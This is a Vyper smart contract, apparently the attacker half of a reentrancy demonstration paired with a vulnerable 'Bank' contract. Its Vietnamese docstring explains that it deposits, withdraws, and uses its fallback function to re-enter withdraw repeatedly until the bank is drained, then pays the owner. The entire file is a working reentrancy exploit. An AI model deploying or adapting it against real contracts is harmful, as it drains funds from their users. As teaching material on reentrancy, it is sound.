# pragma version 0.4.3
"""
@title BankAttacker: contract tấn công cặp reentrancy/Bank
@notice Gửi 1 phần, rồi rút; mỗi lần nhận ETH lại gọi withdraw tiếp cho tới khi bank cạn.
"""

interface IBank:
    def deposit(): payable
    def withdraw(_amount: uint256): nonpayable

bank: IBank
owner: address
chunk: uint256


@deploy
def __init__(_bank: IBank):
    self.bank = _bank
    self.owner = msg.sender


@external
@payable
def attack():
    self.chunk = msg.value
    extcall self.bank.deposit(value=msg.value)
    extcall self.bank.withdraw(msg.value)
    send(self.owner, self.balance)


@external
@payable
def __default__():
    if msg.sender == self.bank.address and self.bank.address.balance >= self.chunk:
        extcall self.bank.withdraw(self.chunk)
